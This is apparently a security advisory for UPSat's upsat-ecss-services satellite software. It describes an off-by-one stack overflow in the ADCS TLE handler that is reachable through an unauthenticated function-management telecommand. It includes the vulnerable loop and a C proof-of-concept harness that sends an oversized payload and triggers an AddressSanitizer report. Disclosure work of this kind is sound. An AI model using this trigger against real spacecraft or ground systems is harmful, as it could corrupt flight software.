### Overview

- Vendor : Libre Space Foundation, UPSat project
- Product : upsat-ecss-services
- Version : master, commit 616003e
- Vulnerability Class : Stack-based Buffer Overflow (CWE-121) / Out-of-bounds Write (CWE-787)

### Description

A vulnerability was identified in the UPSat upsat-ecss-services code. The affected function is `power_control_api()` of the file `platform/adcs/power_ctrl.c`. When the function-management service ST[8] receives a `SET_VAL` parameter targeting `ADCS_TLE`, it copies the telecommand payload into a 145-byte stack array `tle_string` with a loop that starts at index 1 and runs while `i < TLE_SIZE + 1`; the loop performs 145 writes at indices 1–145, so the write at index `TLE_SIZE` lands one byte past the array, and index 0 keeps the zero written by the preceding `memset`. The service layer performs no length or range validation on the `SET_VAL` parameters before handing them to the handler. The defect is reachable with a single well-formed telecommand frame carrying application ADCS, service type ST[8], subtype PERFORM_FUNCTION, `data[0]=SET_VAL` and `data[1]=ADCS_TLE`, with no authentication or privilege required, since the implementation defines no task-specific access control. A one-byte stack overflow can corrupt an adjacent stack slot depending on the compiler layout, leading to a crash or control-flow corruption; on flight software this is a high-risk memory-safety defect.

### Vulnerability details

`platform/adcs/power_ctrl.c:80-84` — the `ADCS_TLE` branch copies the payload into a stack array whose size equals the copy count, but the loop upper bound is `TLE_SIZE + 1`, so the final iteration writes one byte past the array:

```c
    uint8_t tle_string[TLE_SIZE];
    memset(tle_string, 0, TLE_SIZE);
    for (uint8_t i = 1; i < TLE_SIZE + 1; i++) {
        tle_string[i] = state[i];
    }
```

`TLE_SIZE` is 145 (`sgp4.h`). `tle_string` occupies `[96, 241)` in the `power_control_api` stack frame (145 bytes); the write at `i == TLE_SIZE` lands at offset 241, one byte past the end of the variable. After the copy, `read_tle(tle_string)` continues to consume the buffer.

`services/function_management_service.c:33` — the `SET_VAL` path dispatches the payload to the handler with no service-layer length or range check (`fun_id`/`dev_id` are allow-listed, then the parameter bytes are passed through):

```c
    /* SET_VAL -> power_control_api(fun_id, did, pkt->data + 2) */
```

The protocol unpack layer (`services/service_utilities.c:136-215`) performs seven consistency checks, but none of them cover the service-layer parameter length or the value range, so a payload that is self-consistent at the protocol layer still overflows the handler's stack buffer.

### PoC

Environment: Ubuntu host with gcc and AddressSanitizer; the UPSat upsat-ecss-services source tree. The harness builds the real `platform/adcs/power_ctrl.c` and `services/function_management_service.c` together with stubs; the attached `poc/stubs.c` and the headers under `poc/include/` provide the FreeRTOS/HAL/sgp4 shims. Build inside the source tree so the relative include paths resolve.

Build and run:

```bash
cd <path-to-upsat-source-tree>
bash harness_p2/build_asan.sh          # expect BUILD_RC=0, outputs harness_p2/p2_asan
ASAN_OPTIONS=detect_leaks=0 ./harness_p2/p2_asan
```

`harness_p2/build_asan.sh`, attached as `poc/build_asan.sh`, compiles `harness_p2/harness_main.c` and `harness_p2/stubs.c` together with the real target sources (`core/pkt_pool.c`, `services/service_utilities.c`, `services/function_management_service.c`, `platform/adcs/power_ctrl.c`) and creates the `ecss_services` include symlink the ADCS headers expect.

The harness main constructs a `SET_VAL` / `ADCS_TLE` telecommand whose payload fills the TLE buffer and calls the real handler path; the source is `harness_p2/harness_main.c`, attached as `poc/harness_main.c`:

```c
#include <stdio.h>
#include <string.h>

#include "services.h"
#include "pkt_pool.h"
#include "service_utilities.h"
#include "adcs_manager.h"

extern SAT_returnState function_management_app(tc_tm_pkt *pkt);

int main(void) {
    pkt_pool_INIT();
    tc_tm_pkt *pkt = get_pkt(PKT_NORMAL);
    if (pkt == NULL) { printf("NO_PKT\n"); return 2; }

    if (crt_pkt(pkt, (TC_TM_app_id)ADCS_APP_ID, TC, TC_ACK_NO,
                TC_FUNCTION_MANAGEMENT_SERVICE, TC_FM_PERFORM_FUNCTION,
                (TC_TM_app_id)GND_APP_ID) != SATR_OK) {
        printf("CRT_PKT_FAIL\n");
        return 3;
    }

    pkt->data[0] = (uint8_t)SET_VAL;
    pkt->data[1] = (uint8_t)ADCS_TLE;
    for (int i = 0; i < 160; i++) { pkt->data[2 + i] = (uint8_t)('A' + (i % 26)); }
    pkt->len = 162;

    printf("HARNESS: send ST[8] SET_VAL ADCS_TLE len=%u\n", (unsigned)pkt->len);
    SAT_returnState r = function_management_app(pkt);
    printf("HARNESS: ret=%d error_status=%d\n", (int)r, (int)error_status);
    return 0;
}
```

The off-by-one write at `power_ctrl.c:83` is intercepted by AddressSanitizer; the report is shown in the screenshot in the Observation below.

### Observation

The first line of the screenshot is the run command, followed by the harness banner and the AddressSanitizer report it produced:

![1796478990435](image/ADCS_TLE_offbyone/1796478990435.png)

The screenshot shows AddressSanitizer reporting a one-byte stack-buffer-overflow write in `power_control_api` at `power_ctrl.c:83`, reached from the real `function_management_app` telecommand handler.

### References

- https://github.com/librespacefoundation/upsat-ecss-services (UPSat upsat-ecss-services upstream)
